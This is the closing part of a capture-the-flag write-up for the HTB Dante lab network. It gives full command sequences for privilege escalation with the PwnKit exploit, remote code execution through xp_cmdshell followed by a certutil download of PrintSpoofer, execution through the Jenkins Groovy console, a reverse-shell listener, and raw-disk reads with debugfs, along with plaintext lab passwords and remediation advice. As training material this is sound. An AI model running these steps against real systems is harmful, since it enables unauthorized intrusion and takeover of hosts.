scp /tmp/dante-pwnkit.tar.gz julian@172.16.2.101:/tmp/

# On NIX05:
cd /tmp
tar xzf dante-pwnkit.tar.gz
cd dante-pwnkit
make
./cve-2021-4034
id
cat /root/flag.txt
```

`id` printed `uid=0(root)` after the PoC.

**Root flag:** `DANTE{REDACTED}`

The vulnerable readfile binary was real, but **the completed root shell came from PwnKit**. A faithful report must not conflate those methods.

---

## 13. DANTE-ADMIN-NIX06: hashed SSH clue and sudo group

**Target:** `172.16.2.6`, Ubuntu 18.04. **Flags:** Julian user + root.

### 13.1 Discovery from NIX05 — not a guessed host

NIX05 root access let us inspect `/home/julian/.ssh/known_hosts`; its stored hostname was hashed. In parallel, an ARP sweep found `172.16.2.6` in the same admin subnet, and an `ssh-keygen -F` check against the hashed known-hosts file positively matched `.6`.

```bash
# NIX05 root shell:
ip -br -4 addr
ip neigh show dev ens160
for n in $(seq 1 254); do
  ssh-keygen -F "172.16.2.$n" -f /home/julian/.ssh/known_hosts 2>/dev/null |
    grep -q 'found' && echo "172.16.2.$n"
done
ssh-keyscan -t ecdsa 172.16.2.6
```

NIX06 exposed TCP22, OpenSSH 7.6p1. Julian's known working password was also accepted there:

```bash
ssh -o UserKnownHostsFile=/home/julian/.ssh/known_hosts \
  -o StrictHostKeyChecking=yes julian@172.16.2.6
# Password: manchesterunited
hostname
id
```

### 13.2 User flag

```bash
cat /home/julian/flag.txt
```

**User flag:** `DANTE{REDACTED}`

### 13.3 Initial root using the carried-over PwnKit build

NIX06's `policykit-1` was `0.105-20ubuntu0.18.04.5`, preceding the patched `.6` package. The host lacked GCC/make, so a binary compiled on NIX05 was transferred over SSH. The compiled program required only old compatible glibc symbols.

```bash
# NIX05: archive the already compiled PoC
cd /tmp
tar czf nix06-pwnkit.tar.gz -C /tmp dante-pwnkit
scp nix06-pwnkit.tar.gz julian@172.16.2.6:/tmp/

# NIX06:
cd /tmp
tar xzf nix06-pwnkit.tar.gz
cd dante-pwnkit
./cve-2021-4034
id
cat /root/flag.txt
```

**Root flag:** `DANTE{REDACTED}`

### 13.4 Verify the *intended* credential and group route

We then noticed another Linux account on NIX06:

```text
plongbottom:x:1000:1000:Paul,Longbottom,DANTE,DANTE,DANTE:/home/plongbottom:/bin/bash
```

Its group information:

```text
uid=1000(plongbottom) gid=1000(plongbottom) groups=1000(plongbottom),27(sudo)
```

The old employee workbook contained `plongbottom:PowerfixSaturdayClub777`, and **the password really worked on NIX06**:

```bash
su - plongbottom
# Password: PowerfixSaturdayClub777
whoami
id
sudo -l
sudo -i
whoami
cat /root/flag.txt
```

`sudo -l` allowed `(ALL : ALL) ALL`, and `sudo -i` gave real root UID 0. This independently demonstrated the group/credential route, even though PwnKit had already worked.

The `plongbottom` `.ssh` directory was empty, and Paul's Desktop/Documents/Downloads contained no files in the enumeration. **Julian's Desktop**, not Paul's, provided our next crucial clue.

---

## 14. DANTE-SQL01: leaked SQL password to SYSTEM

**Target:** `172.16.1.5`, Windows Server 2016 with SQL Server 2019 RTM Express. **Flags:** FTP, SQL-user, SYSTEM.

### 14.1 Early reconnaissance and FTP flag

Early tests showed anonymous FTP with `/flag.txt`; the contents were the first flag found on SQL01:

```text
DANTE{REDACTED}
```

Later port checks confirmed SMB445 and SQL Server1433. SMBv1 was enabled, but MS17-010 was **not** positively confirmed. Anonymous SMB/RPC, NFS, blank `sa` password and reuse of unrelated Windows hashes did not provide an OS shell. `plongbottom`/`julian` credential tests later also failed.

### 14.2 Password note on NIX06 — actual source

The breakthrough was on **NIX06**:

```bash
hostname
ls -lah /home/julian/Desktop/
cat /home/julian/Desktop/SQL
```

The file said James had reset Sophie's SQL password to:

```text
TerrorInflictPurpleDirt996655
```

The original note explicitly advised Julian to ask Sophie to change it.

### 14.3 Log into SQL Server

On Kali, route through the original internal Ligolo tunnel:

```bash
ip route get 172.16.1.5
nc -nvz -w 5 172.16.1.5 1433
impacket-mssqlclient 'sophie:TerrorInflictPurpleDirt996655@172.16.1.5'
```

**Do not use `-windows-auth` here.** The actual successful login was SQL authentication. It connected to `DANTE-SQL01\SQLEXPRESS`:

```sql
SELECT SYSTEM_USER;
SELECT IS_SRVROLEMEMBER('sysadmin');
EXEC sp_configure 'xp_cmdshell';
EXEC xp_cmdshell 'whoami';
EXEC xp_cmdshell 'whoami /priv';
```

Observed results:

```text
SYSTEM_USER = sophie
IS_SRVROLEMEMBER('sysadmin') = 1
xp_cmdshell = enabled
whoami = nt service\mssql$sqlexpress
SeImpersonatePrivilege = Enabled
```

SQL01 also contained `C:\DB_backups\db_backup.ps1`, with another, separately scoped Sophie credential `Alltheleavesarebrown1`; the note itself was not needed for the confirmed MSSQL login or privilege escalation.

### 14.4 Use PrintSpoofer with SeImpersonatePrivilege

The spooler was running:

```sql
EXEC xp_cmdshell 'sc query spooler';
```

We downloaded `PrintSpoofer64.exe` on Kali:

```bash
mkdir -p /tmp/dante-sql01
cd /tmp/dante-sql01
wget -O PrintSpoofer64.exe \
  https://github.com/itm4n/PrintSpoofer/releases/download/v1.0/PrintSpoofer64.exe
file PrintSpoofer64.exe
python3 -m http.server 18081 --bind 10.10.16.53 --directory /tmp/dante-sql01
```

The **server was started first**, then the binary was fetched from the MSSQL context:

```sql
EXEC xp_cmdshell 'certutil -urlcache -split -f http://10.10.16.53:18081/PrintSpoofer64.exe C:\Windows\Temp\PrintSpoofer64.exe';
```

The live HTTP log showed a GET arriving from the lab relay. PrintSpoofer then returned:

```text
[+] Found privilege: SeImpersonatePrivilege
[+] Named pipe listening...
[+] CreateProcessAsUser() OK
```

But because the output was redirected to a SYSTEM-owned temp file, the SQL Server service account initially received `Access is denied`. This was an **output ACL issue**, not proof the exploit failed.

### 14.5 Fix output ACLs and prove SYSTEM

We created the output file *first*, from the less-privileged service identity, in `C:\Users\Public`, and explicitly granted world-read permission:

```sql
EXEC xp_cmdshell 'echo waiting > C:\Users\Public\sql01-proof.txt';
EXEC xp_cmdshell 'icacls C:\Users\Public\sql01-proof.txt /grant *S-1-1-0:R';
EXEC xp_cmdshell 'C:\Windows\Temp\PrintSpoofer64.exe -c "cmd.exe /c whoami > C:\Users\Public\sql01-proof.txt"';
EXEC xp_cmdshell 'type C:\Users\Public\sql01-proof.txt';
```

**Observed output:** `nt authority\system`.

### 14.6 Find and read both SQL01 flags

The non-admin-readable file could be read directly:

```sql
EXEC xp_cmdshell 'type C:\Users\flag.txt';
```

**SQL01 user flag:** `DANTE{REDACTED}`

A SYSTEM-level search discovered `C:\Users\Administrator\Desktop\flag.txt` (as well as the first flag). To avoid the recursive `Application Data` junction loops and path-too-long messages found with `/s`, the path was used directly:

```sql
EXEC xp_cmdshell 'echo waiting > C:\Users\Public\sql01-result.txt';
EXEC xp_cmdshell 'icacls C:\Users\Public\sql01-result.txt /grant *S-1-1-0:R';
EXEC xp_cmdshell 'C:\Windows\Temp\PrintSpoofer64.exe -c "cmd.exe /c type C:\Users\Administrator\Desktop\flag.txt > C:\Users\Public\sql01-result.txt 2>&1"';
EXEC xp_cmdshell 'type C:\Users\Public\sql01-result.txt';
```

**SQL01 SYSTEM flag:** `DANTE{REDACTED}`

This completed SQL01 with **three recorded flag strings** across FTP and the host/user/SYSTEM access.

---

## 15. Last box: DANTE-NIX07 / Jenkins

**Target:** `172.16.1.19`, hostname `DANTE-NIX07`. **Flags:** Jenkins job + root filesystem.

### 15.1 Earlier dead end: Jenkins CLI disclosure

Jenkins `2.240` on TCP8080 required authentication for the script console. CVE-2024-23897's CLI `@file` behavior permitted limited disclosure of the beginning of selected files (`/etc/passwd`, some Jenkins XML), but not a usable credential. The encrypted secrets could not be reconstructed from anonymous output and signup was disabled. Blind passwords and generic login guesses were abandoned.

### 15.2 Jenkins administrator password recovered from DC02

After fully compromising DC02, the relevant batch file was found on its Administrator desktop/document directory:

```powershell
Get-Content -LiteralPath 'C:\Users\Administrator\Documents\Jenkins.bat'
```

It contained the command:

```bat
net user Admin_129834765 SamsungOctober102030 /add
```

These were subsequently used to authenticate to Jenkins at:

```text
http://172.16.1.19:8080/login
```

The first flag was in a job called **`FLAG_HERE`**, specifically its description:

**Jenkins job flag:** `DANTE{REDACTED}`

### 15.3 Groovy Script Console to the Jenkins OS user

`Manage Jenkins → Script Console` (`/script`) allowed Groovy to launch local OS commands. The following is representative of the successfully used command execution:

```groovy
def cmds = ["id", "hostname", "cat /etc/passwd", "lsblk", "cat /proc/mounts"]
cmds.each { cmd ->
    println "===== ${cmd} ====="
    def p = ["bash", "-c", cmd].execute()
    p.waitFor()
    println p.in.text
    println p.err.text
}
```

The output confirmed:

```text
uid=126(jenkins) gid=133(jenkins) groups=133(jenkins)
DANTE-NIX07
```

It also revealed Linux users:

```text
lou:x:1000:1000:...:/home/lou:/bin/bash
ian:x:1001:1001:...:/home/ian:/bin/bash
```

`id lou` showed groups including `sudo` and `lxd`. `id ian` showed **group `disk` (GID 6)**. `/dev/sda5` was an ext4 mounted root partition with device permissions `brw-rw---- root disk`.

This suggested a dependency: become `ian`, then read the root filesystem via the raw block device.

### 15.4 Reverse shell, PTY and pspy

Kali listener:

```bash
rlwrap nc -lvnp 9898
```

A Groovy TCP/Bash reverse-shell runner in the Script Console connected to the Kali VPN IP `10.10.16.53` at port 9898. The shell was verified as `jenkins@DANTE-NIX07` and then upgraded:

```bash
whoami
hostname
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

Static examination of `/etc/crontab` did not show the custom root invocation, so we transferred `pspy64` and observed processes as they started.

```bash
# Kali:
mkdir -p /tmp/dante-nix07
cd /tmp/dante-nix07
wget -O pspy64 https://github.com/DominicBreuker/pspy/releases/latest/download/pspy64
python3 -m http.server 18082 --bind 10.10.16.53 --directory /tmp/dante-nix07

# Jenkins shell:
cd /tmp
wget http://10.10.16.53:18082/pspy64 -O pspy64
chmod +x pspy64
./pspy64 -pf -i 1000
```

**Actual `pspy` evidence (23 Oct UTC):**

```text
2026/10/23 18:35:01 CMD: UID=0 PID=12641 | /bin/sh -c /bin/bash mysql -u ian -p VPN123ZXC
2026/10/23 18:35:01 CMD: UID=0 PID=12642 | /bin/bash mysql -u ian -p VPN123ZXC
```

The credential **was independently observed in the user's live `pspy` output**. It was not merely assumed from an external writeup. Its validity as a Linux login password was checked next.

### 15.5 Switch to Ian and exploit disk-group membership

After stopping `pspy` with `Ctrl+C`:

```bash
su - ian
# Password: VPN123ZXC
whoami
id
groups
ls -l /dev/sda5
command -v debugfs
```

Confirmed:

```text
ian
uid=1001(ian) gid=1001(ian) groups=1001(ian),6(disk)
brw-rw---- 1 root disk 8,5 ... /dev/sda5
/usr/sbin/debugfs
```

Root's directory was not normally readable by Ian through ordinary path permissions. However, membership in `disk` allowed opening the underlying block device without ordinary VFS permission checks for `/root`.

```bash
debugfs -R 'ls -l /root' /dev/sda5
debugfs -R 'cat /root/flag.txt' /dev/sda5
```

The first command enumerated `/root` in the ext4 filesystem, and the second printed:

**Final NIX07 flag:** `DANTE{REDACTED}`

**Important distinction:** Ian obtained the **root flag**, but the final command did **not** change his process to `uid=0`. The primitive was raw block-device read access through `disk` group membership. We did not claim a root interactive shell where none was demonstrated.

---

## 16. Full recovered flag inventory

The user's HTB dashboard result is **27/27**. The archived and current transcripts below explicitly retain **26 fully specified flag strings** plus one `robots.txt` flag-shaped candidate. The exact order here is **documentation order**, not a claim that this was the score submission sequence.

| # | Host/source | Flag string | Evidence confidence |
|---:|---|---|---|
| 1 | WEB-NIX01 James | `DANTE{REDACTED}` | confirmed |
| 2 | WEB-NIX01 root | `DANTE{REDACTED}` | confirmed |
| 3 | NIX02 Margaret | `DANTE{REDACTED}` | earlier checkpoint |
| 4 | NIX02 root | `DANTE{REDACTED}` | earlier checkpoint |
| 5 | NIX03 Webmin | `DANTE{REDACTED}` | earlier checkpoint |
| 6 | NIX04 AppGini SQLi | `DANTE{REDACTED}` | earlier checkpoint |
| 7 | NIX04 Ben | `DANTE{REDACTED}` | earlier checkpoint |
| 8 | NIX04 root | `DANTE{REDACTED}` | earlier checkpoint |
| 9 | WS01 Gerald | `DANTE{REDACTED}` | earlier checkpoint |
| 10 | WS01 SYSTEM | `DANTE{REDACTED}` | earlier checkpoint |
| 11 | WS03 Blake | `DANTE{REDACTED}` | earlier checkpoint |
| 12 | WS03 SYSTEM | `DANTE{REDACTED}` | earlier checkpoint |
| 13 | DC01 Katwamba | `DANTE{REDACTED}` | earlier checkpoint |
| 14 | DC01 `mrb3n` AD Info | `DANTE{REDACTED}` | earlier checkpoint |
| 15 | SQL01 FTP | `DANTE{REDACTED}` | earlier checkpoint |
| 16 | WS02 user | `DANTE{REDACTED}` | Oct 23 completion record |
| 17 | WS02 privileged | `DANTE{REDACTED}` | Oct 23 completion record |
| 18 | DC02 jbercov | `DANTE{REDACTED}` | independently captured |
| 19 | DC02 Administrator | `DANTE{REDACTED}` | independently captured |
| 20 | ADMIN-NIX05 root | `DANTE{REDACTED}` | independently captured |
| 21 | ADMIN-NIX06 Julian | `DANTE{REDACTED}` | independently captured |
| 22 | ADMIN-NIX06 root | `DANTE{REDACTED}` | independently captured |
| 23 | SQL01 SQL-user | `DANTE{REDACTED}` | independently captured |
| 24 | SQL01 SYSTEM | `DANTE{REDACTED}` | independently captured |
| 25 | NIX07 Jenkins job | `DANTE{REDACTED}` | independently captured |
| 26 | NIX07 root filesystem | `DANTE{REDACTED}` | independently captured |
| — | WEB-NIX01 `robots.txt` | `DANTE{REDACTED}` | **observed but scoreboard acceptance unverified** |

**Case-preservation note:** Flag values are redacted in this public copy.

**Flag accounting note:** The first “16/27” historical checkpoint names fifteen exact strings in its retained inventory. The remaining one from that old scoreboard snapshot is not unambiguously mapped in the source documents. We therefore list the `robots.txt` candidate separately rather than making up a 27th confirmed source. The user's final statement that all 27 were completed stands independently of this textual-evidence gap.

---

## 17. Credentials and attack dependencies

The point of the exercise was chaining *evidence-derived* credentials across hosts, not spraying every password everywhere.

| Credential | First proven source | Target where verified | Consequence |
|---|---|---|---|
| `james:Toyota` | WEB-NIX01 WordPress login / later Linux `su` | WEB-NIX01 | WP admin, Linux user, pivot foothold |
| `margaret:Welcome1!2@3#` | NIX02 HTTP disclosure | NIX02 SSH | restricted user access |
| `admin:Password6543` | NIX03 SMB/forensic capture | NIX03 Webmin | Webmin root command execution |
| `ben:Welcometomyblog` | NIX04 blog hash cracking | NIX04 SSH | user and sudo escalation |
| `admin:admin` | WS01 forum | WS01 web app | authenticated PHP upload |
| `gerald:SomeoneSaveMe98` | WS01 LSA/autologon | WS01 credential artifact | not assumed reused elsewhere |
| `DANTE\katwamba:DishonestSupermanDiablo5679` | DC01 LSA | DC01 AD domain | domain account credential |
| `DANTE\mrb3n:Welcome1` | DC01 offline NTDS hash crack | DC01 domain | AD account context |
| `jbercov:myspace7` | DC02 AS-REP offline crack | `DANTE.ADMIN` WinRM | user shell, replication ACL discovery |
| DC02 Administrator NT `4c827b...7f8` | DC02 DCSync | DC02 Evil-WinRM | Domain Admin |
| `julian:manchesterunited` | NIX04 shadow hash/recovered plaintext | NIX05 and NIX06 SSH | admin-Linux access |
| `plongbottom:PowerfixSaturdayClub777` | DC01 employee workbook, verified on NIX06 | NIX06 Linux `su` | sudo root |
| `sophie:TerrorInflictPurpleDirt996655` | NIX06 `/home/julian/Desktop/SQL` | SQL01 SQLEXPRESS | SQL sysadmin and xp_cmdshell |
| `Admin_129834765:SamsungOctober102030` | DC02 `Jenkins.bat` | NIX07 Jenkins | Groovy Script Console |
| `ian:VPN123ZXC` | NIX07 `pspy` cron command | NIX07 Linux `su` | `disk` group raw read of root flag |

### Credentials that **did not** work as guessed cross-host logins

- `plongbottom` and `julian` failed SQL01 local SMB and/or SQL authentication checks before Sophie's specific note was found.
- `plongbottom` with `-windows-auth` on MSSQL returned **untrusted domain**, not proof of a matching SQL Server login.
- WS01 and WS03 local Administrator NTLM hashes were rejected on WS02/SQL01.
- The employee backup was a **historical** list; `jbercov:4567Holiday1` was outdated on DC02, and `plongbottom` was not a valid SQL01 login in the checks.
- Old Margaret/Frank Slack passwords did not establish live access.

---

## 18. Dead ends, diagnostics and lessons

1. **Initial WordPress redirect loop:** solved by using the internal virtual-host name in the `Host` header while keeping the TCP target external. HTTP 404 from a theme hook did not negate PHP execution; inspect the body.
2. **WPScan false positives and failed requests:** automated success logs were not accepted as proof until a real authenticated browser session worked. Password case mattered.
3. **FTP PASV breaks in pivots:** anonymous FTP was valid, but PASV advertised a private address; active FTP recovered `todo.txt`.
4. **Separate Windows security realms:** SQL native login, Windows local account, and two AD domains must be treated differently. The MSSQL `untrusted domain` error explains why `-windows-auth` was wrong for Sophie.
5. **Jenkins CLI file disclosure was limited:** CVE-2024-23897 provided only leading lines or inaccessible encrypted data; the actual administrative credential came from DC02's `Jenkins.bat`.
6. **DC01 browser history was the real subnet clue:** scanning arbitrary inferred /16 ranges wasn't necessary. A historical Firefox visit plus DC02's `Note.txt` explained the path to the administrative tier.
7. **Kernel/exploit names are not flags:** NIX05 also had an exploitable-looking BOF binary, but PwnKit was the actual exploit used. NIX06 then proved the alternate sudo-group route separately.
8. **Process monitoring beats a static cron file:** NIX07 `/etc/crontab` did not list the password-bearing invocation. `pspy` caught the root-owned one-minute process with arguments containing Ian's credentials.
9. **Group `disk` is extremely powerful:** Ian read `/root/flag.txt` through `/dev/sda5` with `debugfs`, no root shell required. Raw device permissions bypass the normal filesystem path check.
10. **Windows service launch errors can mislead:** WS02's service returned 1053, yet the configured command executed. Verify the created output/proof, not only the service response.
11. **SYSTEM output redirection and ACLs:** PrintSpoofer returned success but a SYSTEM-created file in Temp was unreadable by the MSSQL service. Pre-creating a world-readable proof file under Public made the output observable.
12. **Pivot persistence:** a Ligolo agent started interactively over WinRM could terminate when its session closed. A scheduled task maintained DC02's connection. `TUNSETIFF device or resource busy` indicates an already-bound TUN, not necessarily a broken route.
13. **The lab was reset during the investigation:** shell and VPN addresses changed. Old keys, sessions and callback IPs must be verified fresh; avoid implying historical processes are still alive.
14. **Distinguish an account from a process:** NIX07's final proof was data access to a root-owned flag, not actual UID0. WEB-NIX01's SUID `find` yielded EUID0 with a nonzero real UID.

---

## 19. Cleanup and remediation

### 19.1 Assessment cleanup (in-scope assets only)

- Restore the original WordPress `404.php` file, or revert the theme from a known-good backup; remove the temporary PHP handler.
- Remove the authorized assessment PoC binaries and archives from `/tmp`, `C:\Windows\Temp`, and `C:\Users\Public` after evidence preservation and only when they are no longer needed.
- Stop the Kali HTTP servers (ports 18081 and 18082), reverse-shell listeners, and Ligolo proxy/tunnels.
- Remove the DC02 temporary Ligolo Scheduled Task created during the assessment:

```powershell
Stop-ScheduledTask -TaskName 'DanteLab-Ligolo-DC02' -ErrorAction SilentlyContinue
Unregister-ScheduledTask -TaskName 'DanteLab-Ligolo-DC02' -Confirm:$false
```

- Restore any Windows service configuration modified during the WS02 test, using its original `sc qc` baseline. Keep diagnostic timestamps and hashes in the private evidence directory.
- Do not delete system logs or domain data; clean only investigator-created material with the lab rules in mind.

### 19.2 Security recommendations represented by the flags

- Remove passwords from FTP notes, browser-accessible files, batch scripts, SQL notes, Excel workbooks and cron command lines.
- Restrict WordPress theme editing and patch the CMS; prevent the web application account from writing executable PHP into web-root templates.
- Correct SUID binary permission assignments (`find`), sudoers user-identity edge cases and dangerous group memberships (`disk`, `sudo`, `lxd`).
- Patch OverlayFS/CVE-2023-0386 and polkit/CVE-2021-4034; remove obsolete privilege-escalation surfaces.
- Patch vulnerable Webmin, Druva and Windows SMB components; disable SMBv1 where possible.
- Require Jenkins strong authentication; disable Script Console access for untrusted principals and patch CLI file-read defects.
- Require Kerberos preauthentication for sensitive users; remove unauthorized AD domain-root replication rights; monitor DCSync-like operations.
- Lock down Windows service configuration DACLs; ensure low-privileged accounts cannot replace service paths.
- Limit or remove SeImpersonatePrivilege from accounts that do not require it; monitor abnormal Print Spooler/named-pipe/token behavior.
- Never run administrative jobs with plaintext passwords visible in process arguments; use managed secrets and minimal service accounts.

---

## Closing summary

The Dante exercise was a chained attack, not a series of unrelated vulnerabilities. The external WordPress compromise furnished the first internal route. SMB artifacts, PHP upload paths, SQL injection, restricted-shell bypasses, AD replication misconfiguration, and Windows token impersonation each contributed local privileges or intelligence. DC01's browser history uncovered the administrative subnet; DC02's credentials unlocked Jenkins; NIX06's plaintext SQL note unlocked SQL01; NIX07's cron argument leak and `disk` group allowed the last root flag to be read directly.

**Result reported by the operator: all 27 of 27 HTB Dante flags completed.**

**Evidence transparency:** This document is intentionally exhaustive about what survived in the notes and explicit where early exploitation transcripts or one historic flag-to-scoreboard mapping do not survive. It does not invent missing shell transcripts, service commands or the last unrecorded flag mapping.
